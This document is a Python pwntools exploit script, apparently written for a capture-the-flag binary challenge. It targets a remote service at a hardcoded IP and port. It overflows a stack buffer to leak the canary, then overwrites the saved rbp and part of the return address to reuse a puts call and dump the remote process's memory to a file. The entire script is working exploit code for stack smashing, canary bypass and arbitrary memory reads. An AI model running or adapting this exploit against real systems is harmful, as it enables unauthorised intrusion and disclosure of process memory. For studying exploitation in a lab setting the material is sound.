#!/usr/bin/env python3
"""Dump a remote address range by reading NUL-separated runs with the
puts(buf) primitive at 0x4012a1 and a controlled saved rbp (rbp = T+0x50)."""
import sys, time
from pwn import *

context.log_level = "error"
HOST, PORT = "169.58.126.107", 5000
PUTS_SEQ = 0x12a1


def leak_run(target, timeout=3.0):
    """Return bytes printed by puts(target), or b'' if target byte is NUL,
    or None on failure."""
    for _ in range(4):
        try:
            io = remote(HOST, PORT, timeout=timeout)
            io.recvuntil(b"Enter your name: ", timeout=timeout)
            io.send(b"A" * 72 + b"\x41")
            io.recvuntil(b"Hello, ", timeout=timeout)
            d = io.recvline(timeout=timeout)
            if len(d) < 86:
                io.close(); continue
            canary = b"\x00" + d[73:80]
            io.recvuntil(b"Leave a message for the vault keeper: ", timeout=timeout)
            io.send(b"B" * 72 + canary + p64(target + 0x50) + p16(PUTS_SEQ))
            try:
                out = io.recvrepeat(0.7)
            except Exception:
                out = b""
            io.close()
            marker = b"Message received.\n"
            if marker in out:
                return out.split(marker, 1)[1]
            return None
        except Exception:
            try: io.close()
            except Exception: pass
    return None


def dump(start, end):
    data = {}
    addr = start
    while addr < end:
        run = leak_run(addr)
        if run is None:
            print(f"[!] fail at {addr:#x}", flush=True)
            addr += 1
            continue
        if run == b"":
            data[addr] = 0
            print(f"{addr:#06x}: 00", flush=True)
            addr += 1
            continue
        # trim to region end
        if addr + len(run) > end:
            run = run[:end - addr]
        for i, b in enumerate(run):
            data[addr + i] = b
        hexs = " ".join(f"{b:02x}" for b in run)
        print(f"{addr:#06x}: {hexs}", flush=True)
        addr += len(run)
        # next byte is NUL (or we hit end)
        if addr < end:
            # We don't know if it's NUL vs the run ended due to crash; try
            # reading the next byte explicitly.
            pass
    # write raw
    raw = bytes(data.get(a, 0) for a in range(start, end))
    with open("remote_text.bin", "wb") as f:
        f.write(raw)
    print(f"[+] wrote remote_text.bin ({len(raw)} bytes) for {start:#x}-{end:#x}")


if __name__ == "__main__":
    s = int(sys.argv[1], 16) if len(sys.argv) > 1 else 0x401000
    e = int(sys.argv[2], 16) if len(sys.argv) > 2 else 0x401400
    dump(s, e)
